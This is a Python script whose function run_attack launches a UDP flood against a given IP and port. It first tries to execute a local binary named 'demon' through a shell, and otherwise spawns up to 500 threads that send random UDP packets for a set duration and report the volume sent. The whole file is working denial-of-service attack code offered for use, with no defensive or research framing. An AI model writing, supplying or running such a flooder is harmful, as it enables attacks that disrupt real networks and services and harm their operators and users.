import subprocess
import sys
import os
import time
import threading
import socket

def run_attack(ip, port, duration, size, threads):
    print(f"[Attack] Target: {ip}:{port}, Duration: {duration}s")

    if os.path.exists("demon"):
        os.chmod("demon", 0o755)
        try:
            cmd = f"./demon {ip} {port} {duration} {size} {threads}"
            subprocess.run(cmd, shell=True, timeout=duration + 60)
            return
        except Exception as e:
            print(f"Binary failed: {e}, fallback to Python")

    start = time.time()
    total_sent = 0
    stop_flag = threading.Event()

    def attack_thread():
        nonlocal total_sent
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        payload = os.urandom(size)
        sent = 0
        while not stop_flag.is_set():
            if time.time() - start >= duration:
                break
            try:
                s.sendto(payload, (ip, port))
                sent += size
            except:
                pass
        s.close()
        total_sent += sent

    ts = []
    for _ in range(min(threads, 500)):
        t = threading.Thread(target=attack_thread, daemon=True)
        t.start()
        ts.append(t)

    time.sleep(duration)
    stop_flag.set()
    for t in ts:
        t.join(timeout=2)
    print(f"Sent: {total_sent / (1024*1024):.2f} MB")
